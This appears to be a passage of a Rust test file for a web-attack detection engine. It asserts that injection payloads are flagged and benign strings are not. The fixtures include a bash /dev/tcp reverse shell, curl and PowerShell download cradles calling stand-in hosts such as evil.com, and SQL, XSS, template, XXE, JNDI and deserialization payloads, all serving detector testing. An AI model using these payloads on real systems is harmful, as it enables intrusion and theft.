            ("echo pwn > /tmp/evil.sh", Tier::High, "shell.redirection"),
            ("echo pwn > shell.sh?x=1", Tier::High, "shell.redirection"),
            (
                "curl http://evil.com/s.sh",
                Tier::High,
                "shell.command_chain",
            ),
        ],
    );

    // P1.3 SSRF: W3C Content-Security-Policy strings containing `localhost` are benign.
    assert_benign(
        Language::Ssrf,
        &[
            "default-src 'self' 'unsafe-inline'; connect-src 'self' http://localhost:3000 https://api.example.com",
            "style-src 'self' 'unsafe-inline'; img-src * data:; connect-src http://127.0.0.1:8080",
        ],
    );
    assert_detects(
        Language::Ssrf,
        &[("http://localhost:3000/admin", Tier::High, "ssrf.loopback")],
    );

    // P1.4 SQL: embedded `));(SELECT ...)` stacked breakout.
    assert_detects(
        Language::Sql,
        &[(
            "/embed));(SELECT * FROM (SELECT(SLEEP(5)))vIOt)#",
            Tier::High,
            "sql.stacked_statement",
        )],
    );

    // P2.1 Outermost-container attribution order (`DETECT_ORDER`).
    let engine = Engine::new(Config::default().with_decode());
    let xxe = engine
        .detect(br#"<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>"#)
        .expect("XXE must be detected");
    assert_eq!(xxe.language, Language::Xml);
    let jndi = engine
        .detect(b"${jndi:ldap://127.0.0.1/a}")
        .expect("JNDI must be detected");
    assert_eq!(jndi.language, Language::Lookup);
    let ssti = engine
        .detect(b"{{ cycler.__init__.__globals__.os.popen('cat /etc/passwd').read() }}")
        .expect("SSTI must be detected");
    assert_eq!(ssti.language, Language::Template);
    let shell_path = engine
        .detect(b"; cat /etc/passwd")
        .expect("Shell must be detected");
    assert_eq!(shell_path.language, Language::Shell);
    let ssrf_path = engine
        .detect(b"file:///etc/passwd")
        .expect("SSRF must be detected");
    assert_eq!(ssrf_path.language, Language::Ssrf);

    // P2.2 Built-in public OAST domains (oastify.com, interact.sh, etc.) + opt-in custom domains.
    let builtin_oast = engine
        .detect(b"https://abc123.oastify.com/cb")
        .expect("built-in public OAST subdomain must fire by default");
    assert_eq!(builtin_oast.language, Language::Ssrf);
    assert_eq!(builtin_oast.finding.tier, Tier::High);
    assert_eq!(builtin_oast.finding.construct, "ssrf.oast_domain");
    assert!(
        engine.detect(b"https://not-oastify.com/cb").is_none(),
        "must not match partial domain suffix without dot boundary"
    );
    assert!(
        engine
            .detect(b"https://abc123.corp-oast.internal/cb")
            .is_none()
    );
    let oast_engine = Engine::new(
        Config::default()
            .with_decode()
            .with_ssrf_oast_domains([".corp-oast.internal", "custom-oob.test"]),
    );
    let oast_hit = oast_engine
        .detect(b"https://abc123.corp-oast.internal/cb")
        .expect("configured custom OAST subdomain must fire");
    assert_eq!(oast_hit.language, Language::Ssrf);
    assert_eq!(oast_hit.finding.tier, Tier::High);
    assert_eq!(oast_hit.finding.construct, "ssrf.oast_domain");
    assert!(
        oast_engine
            .detect(b"https://not-corp-oast.internal/cb")
            .is_none(),
        "must not match partial custom domain suffix without dot boundary"
    );

    // P2.3 ServiceNow Apache Commons Jelly `<g:evaluate>` / `<g2:evaluate>`.
    assert_detects(
        Language::Template,
        &[
            (
                r#"<g:evaluate jelly="true">gs.addInfoMessage(1)</g:evaluate>"#,
                Tier::High,
                "template.jelly_evaluate",
            ),
            (
                "<g2:evaluate>var x = 1;</g2:evaluate>",
                Tier::High,
                "template.jelly_evaluate",
            ),
        ],
    );
    assert_benign(
        Language::Template,
        &[
            r#"<a href="https://example.com:8443/evaluate">link</a>"#,
            "<g:evaluated>ok</g:evaluated>",
        ],
    );
}

#[test]
fn benign_fp_cleanup_and_decoder_xss_shell_ssrf_recall() {
    // Group 1: BlazeHTTP & real-world benign FP elimination.
    assert_benign(
        Language::Sql,
        &[
            "union select 关键字怎么用",
            "The union select members from each department to form a committee.",
            "Unexpected token '<';url:https://example.com/app.js",
            r#"Unexpected token '<', "<!doctype "... is not valid JSON"#,
        ],
    );
    // A gzip header is no exemption for a complete injection: the attacker
    // writes the header too (#159). Binary only drops findings below High.
    let gzip_then_sqli =
        b"\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\x03\xed\x9d\x0b\x70\x14\xd5\x99\xc7\x7f\x92\x1b\x8c\xde\xf1\x03\x99\xaa\xbb\xcc\xdd\xee\xff' or 1=1--";
    assert_eq!(
        wafi_semantic::sql::detect(gzip_then_sqli).map(|f| f.tier),
        Some(Tier::High)
    );
    let real_gzip_binary =
        b"\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\x03\xed\x9d\x0b\x70\x14\xd5\x99\xc7\x7f\x92\x1b\x8c\xde\xf1\x03\x99\xaa\xbb\xcc\xdd\xee\xff\x27\x91\x3d\x0a";
    assert!(wafi_semantic::sql::detect(real_gzip_binary).is_none());
    let forged_magic_sqli = b"%PDF-' UNION SELECT username,password FROM users-- ";
    assert_eq!(
        wafi_semantic::sql::detect(forged_magic_sqli).map(|f| (f.tier, f.construct)),
        Some((Tier::High, "sql.union_select"))
    );
    // Real UNION SELECT SQLi must still fire at High.
    assert_detects(
        Language::Sql,
        &[
            ("1 UNION SELECT 1,2,3--", Tier::High, "sql.union_select"),
            (
                "' UNION SELECT username,password FROM users--",
                Tier::High,
                "sql.union_select",
            ),
        ],
    );
    // Redis SCRIPT LOAD exact arity (3 tokens) avoids browser JS error telemetry FPs.
    assert_benign(
        Language::NoSql,
        &["SCRIPT load fail: https://cdn-go.cn/aegis/aegis-sdk/latest/aegis.min.js"],
    );
    assert_detects(
        Language::NoSql,
        &[(
            "SCRIPT LOAD \"return redis.call('get','k')\"",
            Tier::High,
            "nosql.redis_command",
        )],
    );

    // Group 2: Decoder confusables + XSS compiler-frontend upgrades.
    let engine = Engine::new(Config::default().with_decode());
    let circled = engine
        .detect("http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/admin".as_bytes())
        .expect("circled localhost must decode and trigger SSRF");
    assert_eq!(circled.language, Language::Ssrf);
    let ideographic_dot = engine
        .detect("http://127。0。0。1/admin".as_bytes())
        .expect("ideographic dot loopback must decode and trigger SSRF");
    assert_eq!(ideographic_dot.language, Language::Ssrf);

    assert_detects(
        Language::Xss,
        &[
            (
                "<scr<!--comment-->ipt>alert(1)</script>",
                Tier::High,
                "xss.script_tag",
            ),
            (
                "<!--><script>alert(1)</script>-->",
                Tier::High,
                "xss.script_tag",
            ),
            (r#"alert(1)"></script>"#, Tier::High, "xss.script_tag"),
            (
                "new Function`al\\x65rt\\x281\\x29`",
                Tier::High,
                "xss.js_breakout",
            ),
            ("setTimeout('ale'+'rt(2)')", Tier::High, "xss.js_breakout"),
            ("setInterval('ale'+'rt(10)')", Tier::High, "xss.js_breakout"),
            (
                "setTimeout`alert\\u00281\\u0029`",
                Tier::High,
                "xss.js_breakout",
            ),
            ("[7].map(alert)", Tier::High, "xss.js_breakout"),
            ("Set.constructor`alert(1)`", Tier::High, "xss.js_breakout"),
            (
                "Set.constructor('ale'+'rt(13)')();",
                Tier::High,
                "xss.js_breakout",
            ),
            (
                "[].filter.constructor('ale'+'rt(4)')()",
                Tier::High,
                "xss.js_breakout",
            ),
            (
                "open('java'+'script:ale'+'rt(11)')",
                Tier::High,
                "xss.js_breakout",
            ),
            ("'te' * alert('*') * 'xt'", Tier::High, "xss.js_breakout"),
            ("'te' in alert('in') in 'xt'", Tier::High, "xss.js_breakout"),
            (
                r"document.location='java\tscript:alert(1)'",
                Tier::High,
                "xss.javascript_uri",
            ),
        ],
    );

    // Group 3: Shell & Template parser upgrades.
    assert_detects(
        Language::Shell,
        &[
            (";{id}", Tier::High, "shell.command_chain"),
            (
                "python3 -c 'import os; os.system(\"id\")'",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "perl -e 'system(\"id\")'",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "ruby -rsocket -e 'exit if fork'",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "php -r 'system(\"id\");'",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "awk 'BEGIN {system(\"id\")}'",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "reg query HKLM\\SOFTWARE\\Microsoft",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "type C:\\Windows\\win.ini",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
                Tier::High,
                "shell.redirection",
            ),
            (
                r#"{"mtu": "; bash -c \"id\""}"#,
                Tier::High,
                "shell.command_chain",
            ),
            (
                "$c = New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)",
                Tier::High,
                "shell.powershell",
            ),
        ],
    );
    assert_benign(
        Language::Shell,
        &[
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) { id }",
            r#"{"sensor_data":"2;0;4539969;yex^Y=u6;)ZZc(9Yt@GenjWCfTI<qKyp5-E.*vIg}j|cZ8=J&R*op>YiTI*q{fzem1h~m`UYJix?SEV n&`%!qU4X*"}"#,
        ],
    );

    assert_detects(
        Language::Template,
        &[
            (
                r#"{"x":"{{\";\".join(().__class__.__base__.__subclasses__())}}"}"#,
                Tier::High,
                "template.gadget_chain",
            ),
            ("#set($x=7*7)$x", Tier::Medium, "template.probe"),
            ("{% debug %}", Tier::Medium, "template.probe"),
            (
                "{{ request.user.signer.key }}",
                Tier::High,
                "template.gadget_chain",
            ),
            (
                "{{groovy}}println('id'.execute().text){{/groovy}}",
                Tier::High,
                "template.directive_exec",
            ),
            ("${{<%[%'\"}}\\.", Tier::High, "template.probe"),
        ],
    );
    assert_detects(
        Language::Code,
        &[
            (
                "<!--#include virtual=\"/etc/passwd\"-->",
                Tier::High,
                "code.ssi_directive",
            ),
            (
                "<!--#set var=\"x\" value=\"1\"-->",
                Tier::High,
                "code.ssi_directive",
            ),
            ("<?php system('id'); ?>", Tier::High, "code.php_tag"),
        ],
    );

    // Group 4: SSRF built-in OAST (URL + bare header/path), DNS rebinding, NUL truncation.
    assert_detects(
        Language::Ssrf,
        &[
            ("xyz123.oastify.com", Tier::High, "ssrf.oast_domain"),
            ("abc.oast.pro", Tier::High, "ssrf.oast_domain"),
            ("oast.example.invalid", Tier::High, "ssrf.oast_domain"),
            (
                r"/\oast.example.invalid/apache",
                Tier::High,
                "ssrf.oast_domain",
            ),
            (
                "http://localhost.localdomain/admin",
                Tier::High,
                "ssrf.loopback",
            ),
            (
                "http://127.0.0.1.evil.example/a",
                Tier::High,
                "ssrf.loopback",
            ),
            (
                "http://169.254.169.254.evil.example/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            (
                "http://make-127-0-0-1-rebind-169-254-169-254-rr.1u.ms/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            ("http://127.0.0.1%00.evil.com/", Tier::High, "ssrf.loopback"),
        ],
    );
    assert_benign(
        Language::Ssrf,
        &[
            "www.google.com",
            "toast.pro",
            "not-oastify.com",
            "https://example.com/127.0.0.1/status",
        ],
    );
}

#[test]
fn deeper_decoding_new_languages_and_field_context_regressions() {
    use wafi_semantic::context::{Field, FieldContext, Surface};

    // Wave 1: 4-byte overlong UTF-8, U+2044/U+FE12 confusables, PG dollar quotes,
    // SQL derived-table aliases & nested scalar subqueries, JS constant folding,
    // Shell variable assignment/slice folding, PowerShell &('i'+'ex') / backtick cradles,
    // and Python inline eval(compile(...)) / __import__.
    let engine = Engine::new(Config::default().with_decode());
    let overlong4 = engine
        .detect(b"%f0%80%80%ae%f0%80%80%ae%f0%80%80%afetc/passwd")
        .expect("4-byte overlong UTF-8 path traversal must trigger");
    assert_eq!(overlong4.language, Language::Path);
    assert_eq!(overlong4.finding.tier, Tier::High);

    let frac_slash = engine
        .detect("..⁄..⁄etc⁄passwd".as_bytes())
        .expect("U+2044 fraction slash path traversal must trigger");
    assert_eq!(frac_slash.language, Language::Path);

    assert_detects(
        Language::Sql,
        &[
            (
                "' UNION SELECT $$admin$$, $tag$secret$tag$--",
                Tier::High,
                "sql.union_select",
            ),
            (
                "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,version(),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
                Tier::High,
                "sql.subquery",
            ),
        ],
    );

    assert_detects(
        Language::Xss,
        &[
            (
                "window[String.fromCharCode(97,108,101,114,116)](1)",
                Tier::High,
                "xss.js_breakout",
            ),
            ("window[atob('ZXZhbA==')](x)", Tier::High, "xss.js_breakout"),
            ("window['al'+'e'+'rt'](1)", Tier::High, "xss.js_breakout"),
        ],
    );

    assert_detects(
        Language::Shell,
        &[
            (
                "a=ca;b=t;$a$b /etc/passwd",
                Tier::High,
                "shell.command_chain",
            ),
            ("x=whoami;${x:0:6}", Tier::High, "shell.command_chain"),
            ("set a=who&%a:~0,3%ami", Tier::High, "shell.command_chain"),
            (
                "&('i'+'ex') (New-Object Net.WebClient).DownloadString('http://evil/a')",
                Tier::High,
                "shell.powershell",
            ),
            (
                "i`e`x (i`w`r http://evil/x)",
                Tier::High,
                "shell.powershell",
            ),
        ],
    );
    assert_detects(
        Language::Code,
        &[
            (
                "eval(compile('import os;os.system(\"id\")','<string>','exec'))",
                Tier::High,
                "code.python_exec",
            ),
            (
                "__import__('os').popen('id').read()",
                Tier::High,
                "code.python_exec",
            ),
        ],
    );

    // Wave 2: XSS multi-context state machine (CSS hex escapes, entity-decoded srcdoc,
    // SVG/MathML foreign-namespace <style> mXSS, SVG <animate>, attr breakout to style/href).
    assert_detects(
        Language::Xss,
        &[
            (
                r#"<div style="background:url(\6a\61\76\61\73\63\72\69\70\74:alert(1))">"#,
                Tier::High,
                "xss.css_expression",
            ),
            (
                r#"<div style="width:\65\78\70\72\65\73\73\69\6f\6e(alert(1))">"#,
                Tier::High,
                "xss.css_expression",
            ),
            (
                r#"<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>"#,
                Tier::High,
                "xss.script_tag",
            ),
            (
                r#"<svg><style>&lt;img src=x onerror=alert(1)&gt;</style></svg>"#,
                Tier::High,
                "xss.event_handler",
            ),
            (
                r#"<svg><style><![CDATA[<img src=x onerror=alert(1)>]]></style></svg>"#,
                Tier::High,
                "xss.event_handler",
            ),
            (
                r#"<svg><animate attributeName="href" values="javascript:alert(1)" /></svg>"#,
                Tier::High,
                "xss.svg_animate",
            ),
            (
                r#"" style="background:expression(alert(1))""#,
                Tier::High,
                "xss.css_expression",
            ),
            (
                r#"' href='javascript:alert(1)"#,
                Tier::High,
                "xss.javascript_uri",
            ),
        ],
    );
    assert_benign(
        Language::Xss,
        &[
            r#"<style>.btn { color: #333; background: url(/img/a.png); }</style>"#,
            r#"<svg><animate attributeName="opacity" from="0" to="1" dur="1s" /></svg>"#,
        ],
    );

    // Wave 3a: LDAP RFC 4515 / RFC 4526 filter injection (`Language::Ldap`, #164).
    assert_detects(
        Language::Ldap,
        &[
            ("*)(uid=*))(|(uid=*", Tier::High, "ldap.filter_injection"),
            ("admin)(&(password=*))", Tier::High, "ldap.filter_injection"),
            ("*)(objectClass=*", Tier::High, "ldap.filter_injection"),
            (")(|(cn=*))", Tier::High, "ldap.filter_injection"),
            (
                "(|(uid=admin)(uid=root))",
                Tier::High,
                "ldap.filter_injection",
            ),
        ],
    );
    assert_benign(
        Language::Ldap,
        &["(foo) (bar)", "func(a=1)", "(2024)", "hello (world)"],
    );

    // Wave 3b: Deserialization (Java, PHP, .NET), YAML unsafe tags & alias bombs, Prototype Pollution (`Language::Deser`, #164).
    assert_detects(
        Language::Deser,
        &[
            (
                // Base64(`\xac\xed\x00\x05sr\x00\x0cjava.net.URL\x00\x00`)
                "rO0ABXNyAAxqYXZhLm5ldC5VUkwAAA==",
                Tier::High,
                "deser.java_serialized",
            ),
            (
                // Hex(`\xac\xed\x00\x05sr\x00\x11java.lang.Runtime`)
                "aced0005737200116a6176612e6c616e672e52756e74696d65",
                Tier::High,
                "deser.java_serialized",
            ),
            (
                r#"O:8:"stdClass":1:{s:4:"test";s:4:"data";}"#,
                Tier::High,
                "deser.php_object",
            ),
            (
                r#"{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework"}"#,
                Tier::High,
                "deser.dotnet_type",
            ),
            (
                r#"!!python/object/apply:os.system ["id"]"#,
                Tier::High,
                "deser.yaml_tag",
            ),
            (
                "!!javax.script.ScriptEngineManager",
                Tier::High,
                "deser.yaml_tag",
            ),
            (
                "a: &a [\"lol\",\"lol\"]\nb: &b [*a,*a,*a,*a]\nc: &c [*b,*b,*b,*b]\nd: &d [*c,*c,*c,*c]",
                Tier::High,
                "deser.yaml_alias_bomb",
            ),
            (
                r#"{"__proto__":{"isAdmin":true}}"#,
                Tier::High,
                "deser.prototype_pollution",
            ),
            (
                "constructor[prototype][isAdmin]=true",
                Tier::High,
                "deser.prototype_pollution",
            ),
            (
                "a.constructor.prototype.polluted=1",
                Tier::High,
                "deser.prototype_pollution",
            ),
        ],
    );
    assert_benign(
        Language::Deser,
        &[
            "__proto__ documentation article",
            "name: demo\nversion: 1.0\n",
            "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
            r#"{"user":"alice","role":"viewer"}"#,
            // Benign serialized Java app DTO cookie (e.g. eDreams/Opodo FeatureContext):
            // emits Tier::Low clue (`deser.java_serialized_unknown`) without Medium/High FP.
            "rO0ABXNyAFNjb20uZWRyZWFtc29kaWdlby5leHBlcmltZW50cy5mZWF0dXJlLmFwaS5jb250ZXh0LkZlYXR1cmVDb250ZXh0JFNlcmlhbGl6YXRpb25Qcm94eQAAAAAAAAABAgADTAACaWR0AERMY29tL2VkcmVh",
        ],
    );

    // Wave 3c: Redis literal `\r\n` smuggling + SCAN/DUMP, Path NUL-split & NTFS ADS & .env~,
    // XML UTF-16 XXE + XPath injection, Template JSP/ASP.NET directives.
    assert_detects(
        Language::NoSql,
        &[
            (
                r"foo\r\nCONFIG GET *\r\n",
                Tier::High,
                "nosql.redis_command",
            ),
            ("SCAN 0 COUNT 1000", Tier::High, "nosql.redis_command"),
            ("DUMP user:admin", Tier::High, "nosql.redis_command"),
        ],
    );

    assert_detects(
        Language::Path,
        &[
            (
                ".%00./.%00./etc/passwd",
                Tier::High,
                "path.traversal_sensitive",
            ),
            ("/.env~", Tier::High, "path.sensitive_file"),
            ("index.php::$DATA", Tier::High, "path.ntfs_ads"),
            (
                "web.config:$I30:$INDEX_ALLOCATION",
                Tier::High,
                "path.ntfs_ads",
            ),
        ],
    );
    assert_benign(Language::Path, &["/.env.example", "/.env.template"]);

    // UTF-16LE BOM XXE
    let mut utf16_xxe = vec![0xFFu8, 0xFE];
    for &b in br#"<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>"# {
        utf16_xxe.push(b);
        utf16_xxe.push(0);
    }
    let utf16_hit = wafi_semantic::xml::detect(&utf16_xxe).expect("UTF-16LE XXE must trigger");
    assert_eq!(utf16_hit.tier, Tier::High);
    assert_eq!(utf16_hit.construct, "xml.xxe_external_entity");

    assert_detects(
        Language::XPath,
        &[
            (
                "' or count(//user)>0 or 'a'='b",
                Tier::High,
                "xpath.injection",
            ),
            ("'] | //user/password | a['", Tier::High, "xpath.injection"),
            (
                "admin' and string-length(//password)>5 and '1'='1",
                Tier::High,
                "xpath.injection",
            ),
            ("ancestor::*/password", Tier::High, "xpath.injection"),
        ],
    );
    assert_benign(
        Language::XPath,
        &[
            "https://example.com/a/b",
            "foo | bar",
            "std::vector<int>",
            r#"div[class="pt_product-search-result"][id="wrapper"]:nth-child(3)"#,
            r#"google_tag_manager["rm"]["13306464"](32)"#,
        ],
    );

    assert_detects(
        Language::Code,
        &[
            (
                r#"<%@ page import="java.lang.Runtime" %>"#,
                Tier::High,
                "code.jsp_aspnet_directive",
            ),
            (
                r#"<%@ Register TagPrefix="x" Assembly="System.Web" %>"#,
                Tier::High,
                "code.jsp_aspnet_directive",
            ),
        ],
    );

    // Wave 4: Context-aware `detect_field` and cross-field/HPP `detect_request`.
    let accept_ctx = FieldContext::new(Surface::Header).with_name("Accept");
    assert!(
        engine
            .detect_field(
                &accept_ctx,
                b"text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"
            )
            .is_none()
    );
    let accept_log4j = engine
        .detect_field(&accept_ctx, b"${jndi:ldap://evil.com/a}")
        .expect("Log4j in Accept header must still trigger");
    assert_eq!(accept_log4j.language, Language::Lookup);

    let key_nosql_ctx = FieldContext::new(Surface::QueryValue).with_name("user[$ne]");
    let key_hit = engine
        .detect_field(&key_nosql_ctx, b"admin")
        .expect("bracketed MongoDB operator in query key must trigger via detect_field");
    assert_eq!(key_hit.language, Language::NoSql);

    let hpp_verdict = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("id"), b"1' UNION"),
        Field::new(Surface::QueryValue, Some("id"), b"SELECT 1,2,3--"),
    ]);
    assert_eq!(hpp_verdict.effective_tier, Some(Tier::High));
    assert!(hpp_verdict.correlated);
    assert!(hpp_verdict.findings.iter().any(|f| f.from_hpp_assembly));

    let hpp_xss = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("q"), b"<img src=x on"),
        Field::new(Surface::QueryValue, Some("q"), b"error=alert(1)>"),
    ]);
    assert_eq!(hpp_xss.effective_tier, Some(Tier::High));
    assert!(hpp_xss.correlated);
    assert!(hpp_xss.findings.iter().any(|f| f.from_hpp_assembly));

    // Cross-field promotion is removed (#165: on Dev it gained 2 attacks
    // against 3 benign requests): the same Medium probe in two fields
    // stays Medium.
    let multi_med = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("a"), b"{{7*7}}"),
        Field::new(Surface::QueryValue, Some("b"), b"{{9*9}}"),
    ]);
    assert_eq!(multi_med.effective_tier, Some(Tier::Medium));
    assert!(!multi_med.correlated);
}

#[test]
fn all_analysers_handle_arbitrary_bytes_without_panic() {
    let mut state = 0x51a7_cafe_1234_5678u64;
    let mut next = || {
        state = state.wrapping_mul(6364136223846793005).wrapping_add(1);
        (state >> 32) as u8
    };
    let engine = Engine::new(Config::default().with_decode());
    for len in [0usize, 1, 2, 3, 7, 16, 64, 256, 1024] {
        for _ in 0..40 {
            let buf: Vec<u8> = (0..len).map(|_| next()).collect();
            let _ = engine.analyze(&buf);
        }
    }
}
